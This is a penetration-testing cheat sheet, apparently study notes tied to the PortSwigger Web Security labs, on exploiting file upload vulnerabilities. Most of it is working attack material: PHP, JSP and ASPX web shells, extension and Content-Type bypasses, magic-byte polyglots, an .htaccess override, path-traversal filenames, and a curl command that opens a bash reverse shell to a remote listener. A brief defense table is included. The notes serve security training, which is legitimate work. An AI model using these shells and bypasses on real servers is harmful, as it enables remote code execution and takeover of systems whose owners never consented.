# 📤 File Upload Vulnerabilities
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** The app lets you upload files and you can influence the name, type, or content of what lands on the server.
>
> **FLOW:** UPLOAD WEBSHELL → BLOCKED? BYPASS (ext / content-type / magic bytes) → FIND PATH → EXECUTE → RCE
>
> **PRIMARY CHECKS:** `.php`/`.phtml` upload · `Content-Type` swap · double extension · magic-byte prefix
>
> **GOAL:** Get an executable file into a web-reachable directory → remote code execution.

---

## 🎯 OBJECTIVE

The prize is a **web shell** in a directory the server will execute. Most apps try to block that with filters — on extension, MIME type, or content — each of which has well-known bypasses. Even when you can't get code execution, uploads enable stored XSS (SVG/HTML), XXE (SVG/DOCX), SSRF, and path traversal (overwrite via crafted filename).

---

# 🔎 01 — RECON

> [!CHECK]
> Before crafting bypasses, answer:
> - What's the server tech? (`.php`, `.aspx`, `.jsp` shell depends on it)
> - Where do uploads land, and is that path web-accessible/executable?
> - What's validated — extension, `Content-Type`, magic bytes, or content?

---

# 💥 02 — EXPLOITATION

## Baseline web shell
```php
// shell.php
<?php system($_GET['cmd']); ?>
```
Then: `http://site/uploads/shell.php?cmd=id`

## Extension-filter bypasses
```text
shell.phtml  shell.php5  shell.phar  shell.pHp     # alt/upper extensions
shell.php.jpg          # double extension (if only last-checked naively)
shell.jpg.php
shell.php%00.jpg       # null byte (old PHP)
shell.php.             # trailing dot / space (Windows)
shell.php;.jpg
```

## Content-Type bypass
> [!WHEN]
> Server trusts the `Content-Type` header. In Burp, keep the `.php` filename but change the part header:
```http
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg
```

## Magic-byte / content bypass
> [!WHEN]
> Server checks file *content* looks like an image. Prepend a valid signature:
```php
GIF89a;
<?php system($_GET['cmd']); ?>
```

## Config-file override (no direct exec)
> [!WHEN]
> You can't run `.php` but can upload an `.htaccess` / `web.config` to *make* another extension executable.
```apache
# .htaccess  → make .jpg run as PHP
AddType application/x-httpd-php .jpg
```

## Path traversal in filename
```text
filename="../../../../var/www/html/shell.php"
```

## Non-RCE impact
```text
exploit.svg   → stored XSS / XXE
poison.html   → stored XSS if served inline
huge/zip bomb → DoS
```

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> Browsing the uploaded file executes it — `?cmd=id` returns command output. For a reverse shell, start a listener and have the shell call back.

```bash
# upgrade the web shell to interactive
curl 'http://site/uploads/shell.php?cmd=bash+-c+"bash+-i+>%26+/dev/tcp/172.16.5.200/4444+0>%261"'
```

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| **Allowlist** extensions + validate content | Deny everything except known-safe types |
| Store outside web root / non-exec dir | Uploaded files can't be executed |
| Rename on upload (random) | Removes attacker-chosen name & extension |
| Re-encode images | Strips embedded payloads/polyglots |
| Separate domain for user content | Contains stored XSS |

---

# ⚡ 05 — QUICK REFERENCE

| Filter | Bypass |
|---|---|
| Extension blocklist | `.phtml` `.php5` `.phar`, double ext, case |
| Content-Type check | Set part header to `image/jpeg`, keep `.php` |
| Magic-byte check | Prefix `GIF89a;` before `<?php ... ?>` |
| Can't exec PHP | upload `.htaccess` / `web.config` |
| Overwrite files | `../` in `filename` |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **Know what's being validated, then bypass exactly that layer.** Extension → alt extensions/double extension; MIME → forge `Content-Type`; content → magic-byte prefix; everything → `.htaccess` trick. The shell only matters if it lands somewhere **executable and reachable** — always confirm the upload path. No-RCE uploads still win via SVG XSS/XXE.

---

# 🧰 OPERATOR ARSENAL

### Shell payloads by stack
```php
<?php system($_GET['c']); ?>                         <!-- PHP -->
<?=`$_GET[0]`?>                                       <!-- short -->
```
```jsp
<% Runtime.getRuntime().exec(request.getParameter("c")); %>   <!-- JSP -->
```
```aspx
<% Response.Write(new System.Diagnostics.Process(){...}) %>   <!-- ASPX -->
```
### Extension / content bypass matrix
```text
.php .php3 .php4 .php5 .php7 .phtml .pht .phar .inc   .pHp (case)
shell.php.jpg   shell.jpg.php   shell.php%00.jpg   shell.php;.jpg   shell.php....
magic bytes:  GIF89a;  or  \xFF\xD8\xFF (JPEG)  then <?php ...
.htaccess →  AddType application/x-httpd-php .jpg
web.config (IIS) → add handler for .jpg
exiftool image.jpg -Comment='<?php system($_GET[0]); ?>'   # polyglot
```
### Find the upload path
```bash
ffuf -u https://site/uploads/FUZZ -w uploaded-names.txt
# then: curl 'https://site/uploads/shell.php?c=id'
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Determined server stack → correct shell type
> - [ ] Identified what's validated (ext / content-type / magic / content)
> - [ ] Bypassed exactly that layer; confirmed upload path is executable
> - [ ] If no exec → tried `.htaccess`/`web.config`, SVG XSS/XXE
> - [ ] Got `?c=id` output, then upgraded to reverse shell

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
